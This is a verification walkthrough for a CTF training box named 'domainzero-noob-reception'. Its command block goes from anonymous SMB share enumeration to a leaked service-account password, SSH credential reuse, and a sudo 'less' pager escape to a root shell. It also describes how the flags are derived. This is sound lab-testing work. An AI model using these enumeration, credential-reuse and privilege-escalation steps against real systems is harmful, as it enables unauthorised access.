# domainzero-noob-reception — live-platform walkthrough

Verified for real on 2026-12-17: built the box image, provisioned a
real per-team instance through a live `ctf-orchestrator`, and walked
the complete 10-flag chain over real SMB and SSH (plus the real
`less` GTFOBins privesc to root) -- no shortcuts, no reading flags out
of the container filesystem directly. All 10 flags matched the
platform's own `HMAC-SHA256(team_secret, f"{box_id}:{n}")[:10]`
derivation exactly. No bugs found in this box; `tests/test_phase11_domainzero_noob_reception.py`
(docker backend) passes cleanly.

One non-blocking note: a couple of rapid-fire `POST /instances` calls
during back-to-back pytest runs occasionally hit a transient
"provisioning failed" 500, most likely a brief port/network release
race right after destroying the previous instance -- retrying
immediately always succeeded, and a normal team creating one instance
and playing for a while would never hit this pattern. Not something I
could pin to a deterministic root cause; flagging rather than guessing
at a fix.

## Verified chain

```
# Flags 1-2: anonymous SMB enumeration of the public "reception" share
smbclient //<host>/reception -p <smb_port> -N -c "get welcome.txt -"
smbclient //<host>/reception -p <smb_port> -N -c "get staff_directory.txt -"
# staff_directory.txt names an unlisted share: "ops-archive"

# Flags 3-4: connect directly to the unlisted share by name
smbclient //<host>/ops-archive -p <smb_port> -N -c "get readme.txt -"
smbclient //<host>/ops-archive -p <smb_port> -N -c "get backup_svc_config.xml.bak -"
# backup_svc_config.xml.bak leaks svc_helpdesk's password

# Flag 5: a restricted share, using the leaked credential
smbclient //<host>/secure-ops -p <smb_port> -U svc_helpdesk%<leaked_password> \
    -c "get internal_memo.txt -"

# Flag 6: SSH foothold via the same reused credential
ssh svc_helpdesk@<host> -p <ssh_port>   # password: the leaked credential
cat user.txt

# Flag 7: a hint pointing at sudo/GTFOBins
cat notes.txt
sudo -l   # -> (ALL) NOPASSWD: /usr/bin/less

# Flag 8: root-only file via the less GTFOBins escape
sudo less /var/log/secure_ops.log
# inside the pager: !cat /var/log/secure_ops.log

# Flags 9-10: full root shell via the same escape
sudo less /etc/hostname
# inside the pager: !cat /root/decommission_notes.txt /root/root.txt
# (or !/bin/bash for an interactive root shell)
```

Every flag value above is `HLC{<10 hex chars>}`, independently
cross-checked against `hmac.new(team_secret, f"domainzero-noob-reception:{n}", hashlib.sha256).hexdigest()[:10]`
for the `team_secret` the orchestrator was given at instance-create
time -- confirming a live submission on the real platform accepts
these.
